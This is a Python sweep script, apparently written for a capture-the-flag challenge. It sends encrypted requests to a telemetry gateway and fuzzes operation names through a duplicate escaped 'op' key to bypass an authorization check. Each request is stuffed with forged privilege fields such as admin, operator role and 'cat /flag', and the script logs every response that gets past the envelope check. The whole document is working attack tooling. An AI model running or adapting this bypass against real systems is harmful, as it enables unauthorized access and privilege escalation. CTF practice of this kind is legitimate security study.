#!/usr/bin/env python3
"""Run a JSON list of names through the escaped-key op bypass with rich args.
Usage: s3_list_sweep.py <names.json> [rich|empty|both]"""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def call_raw(g, pt_bytes):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    return st, body

def main():
    path = sys.argv[1]
    mode = sys.argv[2] if len(sys.argv) > 2 else "rich"
    names = json.load(open(path))
    if isinstance(names, dict):
        lst = []
        for v in names.values():
            if isinstance(v, list): lst = v; break
        names = lst
    g = gw.Gateway(); g.boot()
    RICH = {"path":"/flag","file":"/flag","filename":"/flag","cmd":"cat /flag","q":"flag","id":"R0000",
            "rule":"R0000","channel":"oa","role":"operator","scope":"operator","access":"oa","level":"oa",
            "typ":"operator","as":"operator","operator":True,"admin":True,"privileged":True,"elevated":True,
            "node":"tele-a1","host":"tele-a1","value":1,"for_s":60,"severity":"crit","enabled":True,
            "owner":"netops","revision":1,"action":"page","metric":"cpu.load","host_glob":"*",
            "guest_token":g.token,"token":g.token,"sid":g.sid,"session":g.sid,"user":"operator",
            "reason":"incident review","service":"blackbox-telemetry-gateway","version":"1.4.2"}
    modes = [("empty", {}), ("rich", RICH)] if mode == "both" else [(mode, RICH if mode=="rich" else {})]
    hits=0; n=0
    for mname, args in modes:
        for name in names:
            pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(args) + '}').encode()
            try: st, body = call_raw(g, pt)
            except Exception as e:
                print("EXC", repr(name), mname, repr(e)[:40], flush=True); time.sleep(1.0); continue
            n += 1
            if not (st == 400 and b"bad envelope" in body):
                hits += 1; print("HIT", mname, repr(name), "=>", st, body[:300], flush=True)
            time.sleep(0.35)
            if n % 50 == 0: print("progress", n, "/", len(names)*len(modes), "hits", hits, flush=True)
        print("done mode", mname, "n", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
